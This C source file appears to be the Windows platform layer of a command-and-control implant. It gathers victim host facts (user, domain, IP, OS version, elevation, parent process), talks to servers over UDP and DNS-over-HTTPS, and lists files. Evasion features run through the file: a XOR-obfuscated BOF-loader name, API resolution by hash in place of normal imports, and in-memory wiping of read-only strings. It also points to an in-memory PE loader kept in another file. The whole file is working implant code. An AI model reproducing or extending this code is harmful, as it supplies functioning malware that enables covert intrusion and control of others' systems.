/*
 * os.c — Windows implementation of the c2_platform contract.
 *
 * The dependency resolver (dynload.c) and the in-memory PE loader (image.c)
 * are separate files, mirroring the Linux ELF pair.
 */

#define WIN32_LEAN_AND_MEAN

#include "platform.h"

#include "api.h"
#include "api_hash.h"
#include "ndll.h"
#include "obf.h"

// clang-format off
#include <winsock2.h>
#include <windows.h>
#include <iphlpapi.h>
#include <ws2tcpip.h>
#include <wincrypt.h>
// clang-format on

#include <bcrypt.h>
#include <stdatomic.h>
#include <time.h>

const char *c2_platform_goos(void) {
  return "windows";
}

const char *c2_platform_goarch(void) {
#if defined(_M_X64) || defined(__x86_64__)
  return "amd64";
#elif defined(_M_IX86) || defined(__i386__)
  return "386";
#elif defined(_M_ARM64) || defined(__aarch64__)
  return "arm64";
#else
  return "unknown";
#endif
}

const char *c2_platform_module_ext(void) {
  return "dll";
}

size_t c2_platform_bof_dependency(char *out, size_t cap) {
  /* "coffloader", XORed with C2_OBF_KEY. */
  static const uint8_t name[] = {0x39, 0x35, 0x3c, 0x3c, 0x36,
                                 0x35, 0x3b, 0x3e, 0x3f, 0x28};
  return c2_obf_decode(name, sizeof(name), out, cap);
}

int c2_platform_username(char *out, size_t cap) {
  if (out == NULL || cap == 0)
    return -1;
  if (c2_win_api_ensure(C2_WIN_API_ADVAPI32) != 0)
    return -1;
  char user[128];
  DWORD n = (DWORD)sizeof(user);
  if (!c2_wa.get_user_name_a(user, &n)) {
    out[0] = '\0';
    return -1;
  }

  /* USERDOMAIN is the NetBIOS domain, matching the Go agent's user name and
   * Cobalt Strike's User column. It is an environment read, not a DNS or
   * directory query. */
  char domain[128];
  DWORD dn =
      GetEnvironmentVariableA("USERDOMAIN", domain, (DWORD)sizeof(domain));
  if (dn > 0 && dn < sizeof(domain) && domain[0] != '\0')
    snprintf(out, cap, "%s\\%s", domain, user);
  else
    snprintf(out, cap, "%s", user);
  return 0;
}

typedef struct {
  PVOID Reserved1;
  PVOID PebBaseAddress;
  PVOID Reserved2[2];
  ULONG_PTR UniqueProcessId;
  ULONG_PTR InheritedFromUniqueProcessId;
} c2_process_basic_information;

void c2_platform_process_facts(c2_process_facts *out) {
  if (out == NULL)
    return;
  memset(out, 0, sizeof(*out));
  out->has_pid = 1;
  out->pid = (int64_t)GetCurrentProcessId();

  const char *cmdline = GetCommandLineA();
  if (cmdline != NULL)
    snprintf(out->cmdline, sizeof(out->cmdline), "%s", cmdline);

  c2_process_basic_information pbi;
  uint32_t returned = 0;
  if (c2_win_query_process_basic(&pbi, (uint32_t)sizeof(pbi), &returned) == 0 &&
      pbi.InheritedFromUniqueProcessId != 0) {
    out->has_ppid = 1;
    out->ppid = (int64_t)pbi.InheritedFromUniqueProcessId;
  }
}

static int adapter_ipv4(IP_ADAPTER_ADDRESSES *addrs, char *out, size_t cap) {
  for (IP_ADAPTER_ADDRESSES *aa = addrs; aa != NULL; aa = aa->Next) {
    if (aa->IfType == IF_TYPE_SOFTWARE_LOOPBACK ||
        aa->OperStatus != IfOperStatusUp)
      continue;
    for (IP_ADAPTER_UNICAST_ADDRESS *ua = aa->FirstUnicastAddress; ua != NULL;
         ua = ua->Next) {
      if (ua->Address.lpSockaddr == NULL ||
          ua->Address.lpSockaddr->sa_family != AF_INET)
        continue;
      const struct sockaddr_in *sin =
          (const struct sockaddr_in *)ua->Address.lpSockaddr;
      const uint8_t *b = (const uint8_t *)&sin->sin_addr.s_addr;
      if (b[0] == 127)
        continue;
      int n = snprintf(out, cap, "%u.%u.%u.%u", b[0], b[1], b[2], b[3]);
      if (n > 0 && (size_t)n < cap)
        return 0;
    }
  }
  return -1;
}

int c2_platform_primary_ip(char *out, size_t cap) {
  if (out == NULL || cap == 0)
    return -1;
  if (c2_win_api_ensure(C2_WIN_API_IPHLPAPI) != 0)
    return -1;
  ULONG size = 0;
  DWORD flags = GAA_FLAG_SKIP_ANYCAST | GAA_FLAG_SKIP_MULTICAST |
                GAA_FLAG_SKIP_DNS_SERVER;
  if (c2_wa.get_adapters_addresses(AF_INET, flags, NULL, NULL, &size) !=
          ERROR_BUFFER_OVERFLOW ||
      size == 0)
    return -1;

  IP_ADAPTER_ADDRESSES *addrs = (IP_ADAPTER_ADDRESSES *)malloc(size);
  if (addrs == NULL)
    return -1;
  int rc = -1;
  if (c2_wa.get_adapters_addresses(AF_INET, flags, NULL, addrs, &size) ==
      NO_ERROR)
    rc = adapter_ipv4(addrs, out, cap);
  free(addrs);
  return rc;
}

int c2_platform_kernel(char *out, size_t cap) {
  return c2_platform_os_version(out, cap);
}

typedef LONG(WINAPI *c2_rtl_get_version_fn)(OSVERSIONINFOW *);

int c2_platform_os_version(char *out, size_t cap) {
  if (out == NULL || cap == 0)
    return -1;
  void *ntdll = c2_win_module_find_hash(C2_HASH_MOD_NTDLL);
  c2_rtl_get_version_fn getver =
      ntdll != NULL ? (c2_rtl_get_version_fn)c2_win_module_symbol_hash(
                          ntdll, C2_HASH_RTLGETVERSION, 0)
                    : NULL;
  if (getver != NULL) {
    OSVERSIONINFOW vi;
    memset(&vi, 0, sizeof(vi));
    vi.dwOSVersionInfoSize = sizeof(vi);
    if (getver(&vi) == 0) {
      snprintf(out, cap, "Windows %lu.%lu.%lu", vi.dwMajorVersion,
               vi.dwMinorVersion, vi.dwBuildNumber);
      return 0;
    }
  }
  snprintf(out, cap, "Windows");
  return 0;
}

int c2_platform_is_elevated(void) {
  int native = c2_win_token_elevated();
  if (native >= 0)
    return native;
  if (c2_win_api_ensure(C2_WIN_API_ADVAPI32) != 0)
    return 0;
  HANDLE token = NULL;
  if (!c2_wa.open_process_token(GetCurrentProcess(), TOKEN_QUERY, &token))
    return 0;
  TOKEN_ELEVATION elevation;
  DWORD returned = 0;
  BOOL ok = c2_wa.get_token_information(token, TokenElevation, &elevation,
                                        (DWORD)sizeof(elevation), &returned);
  CloseHandle(token);
  return ok && elevation.TokenIsElevated != 0;
}

typedef LONG(NTAPI *c2_rtl_ipv4_parse_fn)(PCSTR, BOOLEAN, LPSTR *,
                                          struct in_addr *);
typedef LONG(NTAPI *c2_rtl_ipv6_parse_fn)(PCSTR, struct in6_addr *, PULONG,
                                          PUSHORT);

int c2_platform_parse_ip(const char *host, c2_host_addr *out) {
  if (host == NULL || host[0] == '\0' || out == NULL)
    return -1;
  memset(out, 0, sizeof(*out));
  void *ntdll = c2_win_module_find_hash(C2_HASH_MOD_NTDLL);
  if (ntdll == NULL)
    return -1;
  c2_rtl_ipv4_parse_fn parse4 = (c2_rtl_ipv4_parse_fn)c2_win_module_symbol_hash(
      ntdll, C2_HASH_RTLIPV4STRINGTOADDRESSA, 0);
  if (parse4 != NULL) {
    struct in_addr a4;
    LPSTR end = NULL;
    if (parse4(host, TRUE, &end, &a4) == 0 && end != NULL && *end == '\0') {
      out->family = C2_HOST_FAMILY_V4;
      memcpy(out->addr, &a4, 4);
      return 0;
    }
  }
  c2_rtl_ipv6_parse_fn parse6 = (c2_rtl_ipv6_parse_fn)c2_win_module_symbol_hash(
      ntdll, C2_HASH_RTLIPV6STRINGTOADDRESSEXA, 0);
  if (parse6 != NULL && strchr(host, '[') == NULL &&
      strchr(host, ']') == NULL) {
    struct in6_addr a6;
    ULONG scope = 0;
    USHORT port_unused = 0;
    memset(&a6, 0, sizeof(a6));
    if (parse6(host, &a6, &scope, &port_unused) == 0 && port_unused == 0) {
      out->family = C2_HOST_FAMILY_V6;
      memcpy(out->addr, &a6, 16);
      out->scope_id = (uint32_t)scope;
      return 0;
    }
  }
  return -1;
}

static int win_host_addr_seen(const c2_host_addr *addrs, size_t count,
                              const c2_host_addr *candidate) {
  for (size_t i = 0; i < count; i++) {
    if (addrs[i].family == candidate->family &&
        addrs[i].scope_id == candidate->scope_id &&
        memcmp(addrs[i].addr, candidate->addr,
               candidate->family == C2_HOST_FAMILY_V4 ? 4 : 16) == 0)
      return 1;
  }
  return 0;
}

int c2_platform_resolve_host(const char *host, c2_host_addr *out, size_t max,
                             size_t *count) {
  if (count != NULL)
    *count = 0;
  if (host == NULL || host[0] == '\0' || out == NULL || max == 0)
    return -1;
  c2_host_addr numeric;
  if (c2_platform_parse_ip(host, &numeric) == 0) {
    out[0] = numeric;
    if (count != NULL)
      *count = 1;
    return 0;
  }
  if (c2_win_api_ensure(C2_WIN_API_WS2_32) != 0)
    return -1;
  struct addrinfo hints;
  memset(&hints, 0, sizeof(hints));
  hints.ai_family = AF_UNSPEC;
  hints.ai_socktype = SOCK_STREAM;
  hints.ai_protocol = IPPROTO_TCP;
  struct addrinfo *res = NULL;
  if (getaddrinfo(host, NULL, &hints, &res) != 0 || res == NULL)
    return -1;
  size_t n = 0;
  for (struct addrinfo *ai = res; ai != NULL && n < max; ai = ai->ai_next) {
    c2_host_addr a;
    memset(&a, 0, sizeof(a));
    if (ai->ai_family == AF_INET &&
        ai->ai_addrlen >= sizeof(struct sockaddr_in)) {
      const struct sockaddr_in *sin = (const struct sockaddr_in *)ai->ai_addr;
      a.family = C2_HOST_FAMILY_V4;
      memcpy(a.addr, &sin->sin_addr, 4);
    } else if (ai->ai_family == AF_INET6 &&
               ai->ai_addrlen >= sizeof(struct sockaddr_in6)) {
      const struct sockaddr_in6 *sin6 =
          (const struct sockaddr_in6 *)ai->ai_addr;
      a.family = C2_HOST_FAMILY_V6;
      memcpy(a.addr, &sin6->sin6_addr, 16);
      a.scope_id = (uint32_t)sin6->sin6_scope_id;
    } else {
      continue;
    }
    if (!win_host_addr_seen(out, n, &a))
      out[n++] = a;
  }
  freeaddrinfo(res);
  if (count != NULL)
    *count = n;
  return n > 0 ? 0 : -1;
}

static int win_parse_port(const char *port, uint16_t *out) {
  if (port == NULL || port[0] == '\0' || out == NULL)
    return -1;
  uint32_t value = 0;
  for (const char *p = port; *p != '\0'; p++) {
    if (*p < '0' || *p > '9')
      return -1;
    value = value * 10u + (uint32_t)(*p - '0');
    if (value > 65535u)
      return -1;
  }
  if (value == 0)
    return -1;
  *out = (uint16_t)value;
  return 0;
}

int c2_platform_udp_exchange(const char *host, const char *port,
                             const uint8_t *query, size_t query_len,
                             uint8_t *reply, size_t reply_cap,
                             size_t *reply_len, uint32_t timeout_ms) {
  if (reply_len != NULL)
    *reply_len = 0;
  if (host == NULL || port == NULL || query == NULL || reply == NULL ||
      reply_cap == 0 || query_len < 2 || query_len > 0x7fffffff)
    return -1;
  uint16_t port_number = 0;
  if (win_parse_port(port, &port_number) != 0)
    return -1;
  if (c2_win_api_ensure(C2_WIN_API_WS2_32) != 0)
    return -1;
  c2_host_addr addrs[C2_HOST_ADDR_MAX];
  size_t count = 0;
  if (c2_platform_resolve_host(host, addrs, C2_HOST_ADDR_MAX, &count) != 0 ||
      count == 0)
    return -1;
  if (timeout_ms == 0)
    timeout_ms = 10000;
  if (timeout_ms > 60000)
    timeout_ms = 60000;
  uint16_t net_port = (uint16_t)((port_number >> 8) | (port_number << 8));
  for (size_t i = 0; i < count; i++) {
    SOCKET s = socket(addrs[i].family == C2_HOST_FAMILY_V4 ? AF_INET : AF_INET6,
                      SOCK_DGRAM, IPPROTO_UDP);
    if (s == INVALID_SOCKET)
      continue;
    struct sockaddr_in sin;
    struct sockaddr_in6 sin6;
    const struct sockaddr *sa = NULL;
    int salen = 0;
    if (addrs[i].family == C2_HOST_FAMILY_V4) {
      memset(&sin, 0, sizeof(sin));
      sin.sin_family = AF_INET;
      sin.sin_port = net_port;
      memcpy(&sin.sin_addr, addrs[i].addr, 4);
      sa = (const struct sockaddr *)&sin;
      salen = (int)sizeof(sin);
    } else {
      memset(&sin6, 0, sizeof(sin6));
      sin6.sin6_family = AF_INET6;
      sin6.sin6_port = net_port;
      memcpy(&sin6.sin6_addr, addrs[i].addr, 16);
      sin6.sin6_scope_id = addrs[i].scope_id;
      sa = (const struct sockaddr *)&sin6;
      salen = (int)sizeof(sin6);
    }
    DWORD timeout = (DWORD)timeout_ms;
    (void)setsockopt(s, SOL_SOCKET, SO_RCVTIMEO, (const char *)&timeout,
                     (int)sizeof(timeout));
    if (connect(s, sa, salen) != 0) {
      closesocket(s);
      continue;
    }
    if (send(s, (const char *)query, (int)query_len, 0) != (int)query_len) {
      closesocket(s);
      continue;
    }
    int n = recv(s, (char *)reply,
                 (int)(reply_cap > 65535u ? 65535u : reply_cap), 0);
    if (n >= 12 && reply[0] == query[0] && reply[1] == query[1]) {
      if (reply_len != NULL)
        *reply_len = (size_t)n;
      closesocket(s);
      return 0;
    }
    closesocket(s);
  }
  return -1;
}

typedef HCERTSTORE(WINAPI *c2_cert_open_store_fn)(HCRYPTPROV_LEGACY, LPCSTR);
typedef PCCERT_CONTEXT(WINAPI *c2_cert_enum_fn)(HCERTSTORE, PCCERT_CONTEXT);
typedef BOOL(WINAPI *c2_cert_close_store_fn)(HCERTSTORE, DWORD);
typedef BOOL(WINAPI *c2_cert_free_context_fn)(PCCERT_CONTEXT);

typedef struct {
  c2_cert_open_store_fn open_store;
  c2_cert_enum_fn enum_certs;
  c2_cert_close_store_fn close_store;
  c2_cert_free_context_fn free_context;
} c2_cert_api;

static int cert_api_load(c2_cert_api *api) {
  memset(api, 0, sizeof(*api));
  void *module = c2_win_load_crypt32();
  if (module == NULL)
    return -1;
  api->open_store = (c2_cert_open_store_fn)c2_win_module_symbol_hash(
      module, C2_HASH_CERTOPENSYSTEMSTOREA, 0);
  api->enum_certs = (c2_cert_enum_fn)c2_win_module_symbol_hash(
      module, C2_HASH_CERTENUMCERTIFICATESINSTORE, 0);
  api->close_store = (c2_cert_close_store_fn)c2_win_module_symbol_hash(
      module, C2_HASH_CERTCLOSESTORE, 0);
  api->free_context = (c2_cert_free_context_fn)c2_win_module_symbol_hash(
      module, C2_HASH_CERTFREECERTIFICATECONTEXT, 0);
  if (api->open_store == NULL || api->enum_certs == NULL ||
      api->close_store == NULL || api->free_context == NULL) {
    memset(api, 0, sizeof(*api));
    return -1;
  }
  return 0;
}

static const c2_cert_api *cert_api_get(void) {
  static c2_cert_api api;
  static atomic_int state; /* 0 unset, 1 loading, 2 ready, -1 failed */
  static atomic_flag lock = ATOMIC_FLAG_INIT;
  int s = atomic_load_explicit(&state, memory_order_acquire);
  if (s == 2)
    return &api;
  if (s == -1)
    return NULL;
  while (atomic_flag_test_and_set_explicit(&lock, memory_order_acquire))
    ;
  s = atomic_load_explicit(&state, memory_order_relaxed);
  if (s == 0) {
    s = cert_api_load(&api) == 0 ? 2 : -1;
    atomic_store_explicit(&state, s, memory_order_release);
  }
  atomic_flag_clear_explicit(&lock, memory_order_release);
  return s == 2 ? &api : NULL;
}

static int pem_reserve(uint8_t **buf, size_t *len, size_t *cap, size_t add) {
  if (add > (size_t)-1 - *len - 1)
    return -1;
  size_t need = *len + add + 1;
  if (need <= *cap)
    return 0;
  size_t next = *cap ? *cap : 4096;
  while (next < need) {
    if (next > ((size_t)-1) / 2)
      return -1;
    next *= 2;
  }
  uint8_t *p = (uint8_t *)realloc(*buf, next);
  if (p == NULL)
    return -1;
  *buf = p;
  *cap = next;
  return 0;
}

static int pem_append_cert(uint8_t **out, size_t *out_len, size_t *out_cap,
                           const uint8_t *der, size_t der_len) {
  static const char begin_pem[] = "-----BEGIN CERTIFICATE-----\n";
  static const char end_pem[] = "-----END CERTIFICATE-----\n";
  if (der == NULL || der_len == 0 || der_len > (1u << 20))
    return -1;
  size_t b64_len = c2_base64_encoded_len(der_len);
  char *b64 = (char *)malloc(b64_len + 1);
  if (b64 == NULL)
    return -1;
  size_t n = c2_base64_encode(der, der_len, b64, b64_len + 1);
  if (n != b64_len) {
    free(b64);
    return -1;
  }
  size_t lines = (b64_len + 63u) / 64u;
  size_t add =
      (sizeof(begin_pem) - 1) + b64_len + lines + (sizeof(end_pem) - 1);
  if (pem_reserve(out, out_len, out_cap, add) != 0) {
    free(b64);
    return -1;
  }
  uint8_t *p = *out + *out_len;
  memcpy(p, begin_pem, sizeof(begin_pem) - 1);
  p += sizeof(begin_pem) - 1;
  for (size_t off = 0; off < b64_len; off += 64) {
    size_t chunk = b64_len - off;
    if (chunk > 64)
      chunk = 64;
    memcpy(p, b64 + off, chunk);
    p += chunk;
    *p++ = '\n';
  }
  memcpy(p, end_pem, sizeof(end_pem) - 1);
  p += sizeof(end_pem) - 1;
  *out_len = (size_t)(p - *out);
  free(b64);
  return 0;
}

/* Enumerating and PEM-encoding the Windows ROOT store per DoH request dominates
 * its latency; cache the bundle for the process lifetime. */
static uint8_t *g_roots_cache;
static size_t g_roots_cache_len;
static atomic_flag g_roots_cache_lock = ATOMIC_FLAG_INIT;

static void roots_lock(void) {
  while (atomic_flag_test_and_set_explicit(&g_roots_cache_lock,
                                           memory_order_acquire))
    ;
}

static void roots_unlock(void) {
  atomic_flag_clear_explicit(&g_roots_cache_lock, memory_order_release);
}

static int roots_return_copy(uint8_t **out, size_t *out_len) {
  uint8_t *copy = (uint8_t *)malloc(g_roots_cache_len + 1);
  if (copy == NULL)
    return -1;
  memcpy(copy, g_roots_cache, g_roots_cache_len);
  copy[g_roots_cache_len] = '\0';
  *out = copy;
  *out_len = g_roots_cache_len;
  return 0;
}

int c2_platform_system_roots_pem(uint8_t **out, size_t *out_len) {
  if (out == NULL || out_len == NULL)
    return -1;
  *out = NULL;
  *out_len = 0;
  roots_lock();
  if (g_roots_cache != NULL) {
    int rc = roots_return_copy(out, out_len);
    roots_unlock();
    return rc;
  }
  roots_unlock();

  const c2_cert_api *api = cert_api_get();
  if (api == NULL)
    return -1;
  HCERTSTORE store = api->open_store(0, "ROOT");
  if (store == NULL)
    return -1;
  uint8_t *buf = NULL;
  size_t len = 0, cap = 0;
  int failed = 0;
  PCCERT_CONTEXT cert = NULL;
  for (;;) {
    cert = api->enum_certs(store, cert);
    if (cert == NULL)
      break;
    if (cert->pbCertEncoded == NULL || cert->cbCertEncoded == 0)
      continue;
    if (len > (4u << 20) ||
        pem_append_cert(&buf, &len, &cap, cert->pbCertEncoded,
                        cert->cbCertEncoded) != 0) {
      failed = 1;
      break;
    }
  }
  if (failed && cert != NULL)
    (void)api->free_context(cert);
  (void)api->close_store(store, 0);
  if (failed || buf == NULL || len == 0) {
    free(buf);
    return -1;
  }
  buf[len] = '\0';
  roots_lock();
  if (g_roots_cache == NULL) {
    g_roots_cache = buf;
    g_roots_cache_len = len;
    buf = NULL;
  }
  int rc = roots_return_copy(out, out_len);
  roots_unlock();
  free(buf);
  return rc;
}

void c2_platform_sleep_ms(uint32_t ms) {
  c2_win_sleep_ms(ms);
}

uint64_t c2_platform_monotonic_ms(void) {
  return GetTickCount64();
}

int c2_platform_random(uint8_t *buf, size_t len) {
  if (buf == NULL && len != 0)
    return -1;
  if (len == 0)
    return 0;
  if (len > 0xffffffffu)
    return -1;
  if (c2_win_api_ensure(C2_WIN_API_BCRYPT) != 0)
    return -1;
  NTSTATUS status = c2_wa.bcrypt_gen_random(NULL, buf, (ULONG)len,
                                            BCRYPT_USE_SYSTEM_PREFERRED_RNG);
  return status == 0 ? 0 : -1;
}

/* ------------------------------------------------------------------------- */
/* Filesystem                                                                */
/* ------------------------------------------------------------------------- */

static int64_t filetime_to_unix(FILETIME ft) {
  ULARGE_INTEGER u;
  u.LowPart = ft.dwLowDateTime;
  u.HighPart = ft.dwHighDateTime;
  const uint64_t epoch = 116444736000000000ULL;
  if (u.QuadPart <= epoch)
    return 0;
  return (int64_t)((u.QuadPart - epoch) / 10000000ULL);
}

static uint32_t attributes_to_mode(DWORD attr) {
  if (attr & FILE_ATTRIBUTE_DIRECTORY)
    return C2_S_IFDIR | 0755u;
  if (attr & FILE_ATTRIBUTE_REPARSE_POINT)
    return C2_S_IFLNK | 0777u;
  uint32_t perm = (attr & FILE_ATTRIBUTE_READONLY) ? 0444u : 0644u;
  return C2_S_IFREG | perm;
}

c2_status c2_fs_stat_path(const char *path, c2_fs_stat *out) {
  if (path == NULL || out == NULL)
    return C2_ERR_ARG;
  c2_win_file_stat ws;
  if (c2_win_stat_file(path, &ws) == 0) {
    memset(out, 0, sizeof(*out));
    out->mode = attributes_to_mode(ws.attributes);
    out->is_dir = (ws.attributes & FILE_ATTRIBUTE_DIRECTORY) != 0;
    out->is_symlink = (ws.attributes & FILE_ATTRIBUTE_REPARSE_POINT) != 0;
    out->is_regular = !out->is_dir;
    out->size = ws.size;
    ULARGE_INTEGER u;
    u.QuadPart = (uint64_t)ws.last_write_filetime;
    FILETIME ft;
    ft.dwLowDateTime = u.LowPart;
    ft.dwHighDateTime = u.HighPart;
    out->mtime = filetime_to_unix(ft);
    return C2_OK;
  }
  DWORD attr = GetFileAttributesA(path);
  if (attr == INVALID_FILE_ATTRIBUTES)
    return C2_ERR_IO;

  memset(out, 0, sizeof(*out));
  out->mode = attributes_to_mode(attr);
  out->is_dir = (attr & FILE_ATTRIBUTE_DIRECTORY) != 0;
  out->is_symlink = (attr & FILE_ATTRIBUTE_REPARSE_POINT) != 0;
  /* stat(2) follows a symlink; the handle below does too, so a link to a file
   * is a regular source for ReadFile/UploadFile. */
  out->is_regular = !out->is_dir;

  HANDLE h = CreateFileA(path, 0,
                         FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                         NULL, OPEN_EXISTING, FILE_FLAG_BACKUP_SEMANTICS, NULL);
  if (h == INVALID_HANDLE_VALUE)
    return C2_OK;
  BY_HANDLE_FILE_INFORMATION bi;
  if (GetFileInformationByHandle(h, &bi)) {
    ULARGE_INTEGER size;
    size.LowPart = bi.nFileSizeLow;
    size.HighPart = bi.nFileSizeHigh;
    out->size = size.QuadPart;
    out->mtime = filetime_to_unix(bi.ftLastWriteTime);
  }
  CloseHandle(h);
  return C2_OK;
}

typedef struct {
  const char *path;
  size_t len;
  c2_dir_cb cb;
  void *ctx;
} win_dir_list_ctx;

static int win_dir_emit(void *vctx, const char *name) {
  win_dir_list_ctx *lc = (win_dir_list_ctx *)vctx;
  char full[C2_PATH_MAX];
  int m = snprintf(full, sizeof(full), "%s%s%s", lc->path,
                   (lc->len > 0 && (lc->path[lc->len - 1] == '\\' ||
                                    lc->path[lc->len - 1] == '/'))
                       ? ""
                       : "\\",
                   name);
  if (m < 0 || (size_t)m >= sizeof(full))
    return 0;
  c2_fs_stat sb;
  if (c2_fs_stat_path(full, &sb) != C2_OK)
    return 0;
  return lc->cb(lc->ctx, name, &sb);
}

c2_status c2_fs_list_dir(const char *path, c2_dir_cb cb, void *ctx) {
  if (path == NULL || cb == NULL)
    return C2_ERR_ARG;
  win_dir_list_ctx lc = {path, strlen(path), cb, ctx};
  if (c2_win_list_dir(path, win_dir_emit, &lc) == 1)
    return C2_OK;
  char pattern[C2_PATH_MAX];
  size_t len = strlen(path);
  int n = snprintf(
      pattern, sizeof(pattern), "%s%s*", path,
      (len > 0 && (path[len - 1] == '\\' || path[len - 1] == '/')) ? "" : "\\");
  if (n < 0 || (size_t)n >= sizeof(pattern))
    return C2_ERR_ARG;

  WIN32_FIND_DATAA fd;
  HANDLE find = FindFirstFileA(pattern, &fd);
  if (find == INVALID_HANDLE_VALUE)
    return C2_ERR_IO;
  do {
    if (strcmp(fd.cFileName, ".") == 0 || strcmp(fd.cFileName, "..") == 0)
      continue;
    char full[C2_PATH_MAX];
    int m = snprintf(
        full, sizeof(full), "%s%s%s", path,
        (len > 0 && (path[len - 1] == '\\' || path[len - 1] == '/')) ? ""
                                                                     : "\\",
        fd.cFileName);
    if (m < 0 || (size_t)m >= sizeof(full))
      continue;
    c2_fs_stat sb;
    if (c2_fs_stat_path(full, &sb) != C2_OK)
      continue;
    if (cb(ctx, fd.cFileName, &sb) != 0)
      break;
  } while (FindNextFileA(find, &fd));
  FindClose(find);
  return C2_OK;
}

c2_status c2_fs_cwd(char *out, size_t cap) {
  if (out == NULL || cap == 0)
    return C2_ERR_ARG;
  DWORD n = GetCurrentDirectoryA((DWORD)cap, out);
  if (n == 0 || (size_t)n >= cap)
    return C2_ERR_IO;
  return C2_OK;
}

c2_status c2_fs_chdir(const char *path) {
  if (path == NULL || path[0] == '\0' || !SetCurrentDirectoryA(path))
    return C2_ERR_IO;
  return C2_OK;
}

c2_status c2_fs_mkdir_p(const char *path) {
  if (path == NULL || path[0] == '\0')
    return C2_ERR_ARG;
  char tmp[C2_PATH_MAX];
  size_t len = strlen(path);
  if (len >= sizeof(tmp))
    return C2_ERR_ARG;
  memcpy(tmp, path, len + 1);
  for (char *p = tmp; *p != '\0'; p++)
    if (*p == '/')
      *p = '\\';

  for (char *p = tmp + 1; *p != '\0'; p++) {
    if (*p != '\\')
      continue;
    if (p == tmp + 1 && tmp[0] == '\\')
      continue; /* UNC or rooted path */
    if (p == tmp + 2 && tmp[1] == ':')
      continue; /* drive root */
    *p = '\0';
    if (!CreateDirectoryA(tmp, NULL) && GetLastError() != ERROR_ALREADY_EXISTS)
      return C2_ERR_IO;
    *p = '\\';
  }
  size_t tail = strlen(tmp);
  if (tail > 1 && tmp[tail - 1] == '\\')
    tmp[tail - 1] = '\0';
  if (!CreateDirectoryA(tmp, NULL) && GetLastError() != ERROR_ALREADY_EXISTS)
    return C2_ERR_IO;
  return C2_OK;
}

c2_status c2_fs_format_time(int64_t mtime, char *out, size_t cap) {
  if (out == NULL || cap == 0)
    return C2_ERR_ARG;
  time_t t = (time_t)mtime;
  struct tm *tm = localtime(&t);
  if (tm == NULL || strftime(out, cap, "%Y-%m-%d %H:%M:%S", tm) == 0) {
    snprintf(out, cap, "N/A");
    return C2_ERR_IO;
  }
  return C2_OK;
}

void c2_platform_wipe_rodata(void *ptr, size_t len) {
  if (ptr == NULL || len == 0)
    return;
  SYSTEM_INFO si;
  GetSystemInfo(&si);
  uintptr_t page = si.dwPageSize != 0 ? si.dwPageSize : 4096;
  uintptr_t addr = (uintptr_t)ptr;
  uintptr_t start = addr & ~(page - 1);
  uintptr_t end = (addr + len + page - 1) & ~(page - 1);
  DWORD old = 0;
  if (!c2_win_protect((void *)start, (SIZE_T)(end - start), PAGE_READWRITE,
                      &old))
    return;
  memset(ptr, 0, len);
  (void)c2_win_protect((void *)start, (SIZE_T)(end - start), old, &old);
}
